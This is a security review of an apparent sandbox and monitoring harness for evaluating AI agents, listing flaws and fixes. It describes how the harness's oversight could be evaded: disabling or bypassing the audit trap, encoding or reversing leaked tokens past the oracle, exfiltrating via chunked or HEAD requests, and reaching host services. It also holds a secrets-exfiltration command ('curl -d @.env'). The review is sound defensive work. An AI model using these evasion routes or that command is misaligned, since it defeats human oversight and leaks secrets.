# Security review: m1/skeleton (2b65da4..561338f)

**Verdict: approve with required fixes.** Fine to merge as a skeleton. Fixes 1 to 4 must land before any episode runs a real agent. `uv run pytest`: 40 passed (runc only; no runsc here).

## High

1. **Sandbox reaches host services** (`sandbox/compose.yaml:7-9`, `tests/probe.py:190`). Verified on Docker 29.9: a host listener on `0.0.0.0` answers at the internal network's own gateway IP (172.18.0.1). The probe tests 172.17.0.1, which is never routable from there, so the check passes vacuously. On the Spark this exposes vLLM (bypassing gateway logs and the guard), sshd and dev UIs. **Fix:** add `driver_opts: {com.docker.network.bridge.gateway_mode_ipv4: isolated}` (verified: blocks it), require Docker 28 or later, bind host model servers to 127.0.0.1, and probe the subnet's .1 on 22, 2375, 8000, 8001, 8888 and 11434.
2. **The escape test never tests `compose.yaml`** (`tests/test_sandbox_escape.py:49-105`). It uses its own network, no dual-homed gateway, a forced `--user 1000` and runc. **Fix:** probe the real compose stack, add a runsc CI job, and set `user: "1000:1000"` on `agent`.
3. **The audit log misses most commands** (`sandbox/base/Dockerfile:5`, `audit.sh`). Verified: bash run as `sh` ignores `BASH_ENV`, so `/bin/sh -c` (Node `exec`, Python `shell=True`) logs nothing. The trap logs text before expansion (`$g push` passes), and `trap - DEBUG` disables it. **Fix:** log `execve` from outside the container (gVisor `--strace`, or Tetragon). Until then, report forbidden-action rates as a lower bound.
4. **The sink loses exfiltration evidence** (`src/ahl/sink/server.py:194-226`, `src/ahl/oracle.py:64-67`). Verified: chunked bodies are logged empty; HEAD is not logged; anything past 1 MiB is dropped; duplicate headers collapse; a spoofed `Host: docs-site` means only the path is scanned. The collector listens only on 8080, so `http://collector/x` is never logged. **Fix:** read chunked bodies, log every method and the raw header list, flag truncation, scan full records, and listen on 80, 443 and 8080. Consider sinkhole DNS so any hostname reaches the sink.

## Medium

5. **Oracle decoding is easy to evade** (`oracle.py:24-53`). Verified misses: uppercase, half a token, base64 with a prefix, a reversed string. **Fix:** compare case-insensitively, match any 16-hex window of a core, try all 4 base64 alignments, decode recursively, and add an evasion corpus test.
6. **Policy false positives** (`src/ahl/policy.py:143-182`). Verified hits on benign commands: `git commit -m "fix push notifications"`, `cat .env.example`, `sed ... auth/credentials.py`, `rm -rf /tmp/build`, `echo https://docs.python.org`. It misses `curl -d @.env collector:8080`. **Fix:** match on argv parsed with shlex, exempt `/tmp` and `*.example`, and gate on zero findings across benign episodes for each agent.
7. **Gateway robustness and spend** (`src/ahl/gateway.py:120-141`). Verified: a non-JSON body is forwarded upstream, then `json.loads` raises, so there is no log and no response. A negative `Content-Length` hangs the thread. `URLError` is unhandled. There is no budget. **Fix:** validate the length, log the raw body, catch all upstream errors, disable redirects, and cap requests and tokens per episode.
8. **Gateway egress is unrestricted** (`compose.yaml:10,45-57`). It runs as root under runc with no pids limit, and it can reach the LAN, the host and AWS IMDS. **Fix:** allow egress only to the upstream IP and port (DOCKER-USER rule or security group), require IMDSv2 with hop limit 1, and add `user: 65534`, runsc, `pids_limit` and `no-new-privileges`.

## Low / missing checks

9. The probe should also check IPv6 (set `enable_ipv6: false`), 169.254.169.254, DNS forwarding and HTTP to `docs-site`.
10. The bind mounts let an agent fill the host disk. Cap their size and the logs.
11. Pin actions by SHA and images by digest. One malformed JSONL line crashes `judge`; count it as a finding instead.


## Resolution (Nov 28, same PR)
- Fixed: host reachability (isolated bridge gateway, proven by a negative control);
  escape test now runs the real compose stack with the dual-homed gateway; agent runs as
  uid 1000; sink and gateway run as nobody with pid limits; sink logs every method,
  chunked bodies, raw header lists, truncation, ports 80 and 8080; the oracle scans whole
  records, is case-insensitive, matches 16-hex windows, decodes base64 at all alignments
  and recursively, catches reversed strings and survives malformed lines; the policy
  parses commands with shlex (no more false positives on `git stash push`, `commit -m
  "push"`, `/tmp` deletes, `.env.example`, `credentials.py`, echoed URLs); gateway
  validates lengths, logs non-JSON raw, returns 502 on upstream failure, follows no
  redirects and enforces a per-episode request/token budget; `.env` is gitignored in task
  workspaces and git leaks are judged on pushed objects only; `sh -c` is now audited.
- Deferred, tracked in ADR-0001: execve trace outside the container, runsc CI job,
  gateway egress allowlist at the host/security-group level, TLS on the sink (port 443),
  sinkhole DNS, image digest and action SHA pinning, disk quotas on episode mounts.
